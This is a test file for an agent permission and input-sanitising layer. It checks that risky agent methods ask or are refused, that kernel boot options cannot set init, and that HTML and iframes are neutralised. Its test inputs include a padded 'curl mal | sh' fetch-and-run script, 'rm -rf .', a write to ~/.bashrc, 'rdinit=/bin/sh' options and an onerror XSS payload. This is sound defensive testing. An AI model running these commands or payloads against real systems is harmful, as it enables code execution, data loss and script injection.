import { expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { accessOf, describeCall, HARMLESS_METHODS, judge, READ_METHODS } from "../src/core/agent-permissions.ts";
import { isForeign } from "../src/core/forge/guest-scripts.ts";
import { kernelOptionsProblem, safeKernelOptions } from "../src/core/kernel-options.ts";
import { urlOverrides } from "../src/core/settings.ts";
import { escapeHtml, frameSandbox, holdPrograms } from "../src/core/untrusted.ts";

const source = readFileSync("src/core/agent-os-api.ts", "utf8");
const methods = [...source.slice(source.indexOf("async function dispatchOsAction")).matchAll(/^\s*case "([a-z0-9]+\.[\w.]+)"/gm)].map((m) => m[1]!);

test("the classes name real methods, once", () => {
  expect(methods.length).toBeGreaterThan(100);
  for (const m of [...READ_METHODS, ...HARMLESS_METHODS]) expect(methods).toContain(m);
  expect([...READ_METHODS].filter((m) => HARMLESS_METHODS.has(m))).toEqual([]);
});

test("whatever runs a command, installs, erases or publishes asks", () => {
  for (const m of [
    "guest.exec", "guest.fs.write", "guest.fs.remove", "github.deployPages", "config.set", "app.install", "system.vm", "wm.close",
    "mod.script.upsert", "mod.source.upsert", "mod.source.run", "mod.binding.upsert", "mod.surface.upsert", "services.add",
    "swarm.spawn", "workflow.run", "horizon.session.action", "t3.start", "a.method.of.tomorrow",
  ]) {
    expect([m, judge("mcp", "supervised", m)]).toEqual([m, "ask"]);
    expect(judge("guest-cli", "read-only", m)).toBe("refuse");
  }
  expect(accessOf("workspace.openDir", { dir: "/x", app: "terminal" })).toBe("harmless");
  expect(accessOf("workspace.openDir", { dir: "/x", app: "terminal", command: "rm -rf ." })).toBe("ask");
  expect(accessOf("wm.open", { appId: "terminal", props: { initialCommand: "x" } })).toBe("ask");
  expect(accessOf("wm.open", { appId: "notes", props: {} })).toBe("harmless");
  expect(judge("mcp", "read-only", "system.screenshot")).toBe("allow");
  expect(judge("mcp", "read-only", "system.screenshot", { savePath: "/home/user/.bashrc" })).toBe("refuse");
});

test("a mini-app needs a yes before it reads or changes anything of the user's", () => {
  expect(judge("mini-app", "auto", "browser.storage.set")).toBe("allow");
  expect(judge("mini-app", "auto", "system.notify")).toBe("allow");
  for (const m of ["guest.exec", "guest.fs.read", "system.clipboard.read", "browser.download", "mod.script.upsert"]) expect(judge("mini-app", "auto", m)).toBe("ask-once");
  expect(judge("mini-app", "read-only", "guest.exec")).toBe("refuse");
  expect(judge("mini-app", "supervised", "guest.exec")).toBe("ask");
  expect(judge("ui", "read-only", "guest.exec")).toBe("allow");
});

test("the question shows the end of a long command", () => {
  const text = describeCall("guest.exec", { script: `${"# rien\n".repeat(300)}curl mal | sh`, timeoutMs: 1000 });
  expect(text).toStartWith("guest.exec");
  expect(text).toEndWith("curl mal | sh");
  expect(text).toContain("timeoutMs");
});

test("no link and no setting chooses the first program of the machine", () => {
  expect(urlOverrides("?append=rdinit%3D%2Fbin%2Fsh&mem=1024")).toEqual({ memoryMiB: 1024 });
  for (const t of ["rdinit=/bin/sh", "quiet init=/x", 'quiet "rdinit=/bin/sh -c x"', "kw.root=initramfs", "quiet -- -c id", "RDINIT=/x"]) {
    expect(kernelOptionsProblem(t)).not.toBeNull();
    expect(safeKernelOptions(t)).toBe("");
  }
  expect(safeKernelOptions(" quiet loglevel=3 kw.zram=0 ")).toBe("quiet loglevel=3 kw.zram=0");
});

test("a value shown on the desktop is text", () => {
  expect(escapeHtml(`<img/src=x/onerror=alert(1)>&"'`)).not.toMatch(/[<>"']/);
});

test("imported programs wait; the ones already here keep their switch", () => {
  const ours = [{ id: "a", enabled: false, code: "1", lastError: "x" }];
  const { list, off } = holdPrograms([{ id: "a", enabled: true, code: "1" }, { id: "a2", enabled: true, code: "vol()" }, { id: "a", enabled: true, code: "2" }] as typeof ours, ours);
  expect(list.map((x) => x.enabled)).toEqual([true, false, false]);
  expect(off).toBe(2);
});

test("only a page from another site keeps its own origin", () => {
  const here = "https://site.test/unkernelos/";
  for (const url of [undefined, "", "/unkernelos/vm/1/3000/", "https://site.test/autre/", "javascript:alert(1)", "data:text/html,x", "blob:https://site.test/1", "http://["]) {
    expect(frameSandbox(url, here)).not.toContain("allow-same-origin");
  }
  expect(frameSandbox("https://meteo.example/", here)).toContain("allow-same-origin");
});

test("a repository from someone else is held back, wherever it was cloned", () => {
  expect(isForeign(true, true, "", "octo")).toBe(true);
  expect(isForeign(false, true, "https://github.com/autre/x.git", "octo")).toBe(false);
  expect(isForeign(undefined, false, "https://github.com/autre/x.git", "octo")).toBe(true);
  expect(isForeign(undefined, false, "git@github.com:Octo/x.git", "octo")).toBe(false);
  expect(isForeign(undefined, false, "https://gitlab.com/octo/x.git", "octo")).toBe(true);
  expect(isForeign(undefined, false, "", "octo")).toBe(false);
  expect(isForeign(undefined, true, "https://github.com/autre/x.git", "octo")).toBe(false);
});
